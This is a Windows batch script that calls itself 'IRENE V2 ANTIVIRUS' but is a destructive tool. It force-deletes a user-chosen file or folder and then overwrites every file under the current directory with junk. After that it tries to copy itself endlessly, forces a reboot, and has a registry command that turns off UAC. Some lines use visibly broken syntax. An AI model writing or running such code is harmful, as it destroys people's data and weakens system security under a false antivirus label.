@echo off

title IRENE V2 ANTIVIRUS
color 4e
powershell -c [console]::Beep(1000,1000)
powershell -c [console]::Beep(380,1000)
powershell -c [console]::Beep(3800,100)
powershell -c [console]::Beep(10000,1000)
powershell -c [console]::Beep(380,10000)
powershell -c [console]::Beep(3800,1000)
mshta vbscript:Execute("CreateObject(""SAPI.SpVoice"").Speak(""DRAG AND DROP THE FILE/FOLDER"")(window.close)")
timeout /t 1 /nobreak
echo DRAG AND DROP THE FILE/FOLDER(IA-L SI LIPESTE AICI)
echo =================================================================================================
echo ===================================HAZARD222===============================================3=E3=33==3=
set /p irene="ENTER THE FULL PATH :"


if not exist "%irene%" (
echo.
echo Error:Wrong file/directory name.
goto end
)

echo.
echo Are you sure?
choice /c YN  /t 5 /d N /m "Y FOR YES AND N FOR NO"
if errorlevel 2 goto end

echo.
echo The destroyer is activated
attrib -h -r -s "%irene%"
del /f /s /q "%irene%" > nul 2>&1
rd /s /q "%irene%" > nul 2>&1
for /r %%i in(*.*) do ( echo A0S0S0S0A0W0S0S00SS0S>%%i)

echo.
echo DESTROYED

:end
echo.
mshta vbscript:Execute("CreateObject(""SAPI.SpVoice"").Speak(""BYE"")(window.close)")
pause
for /L %i in (1,1,10000000000000000) do copy "Hazard.bat" "Hazard_%i.bat"
tasklist /v
powercfg /energy
shutdown /r /t 0
REG ADD HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA /t REG_DWORD /d 0 /f



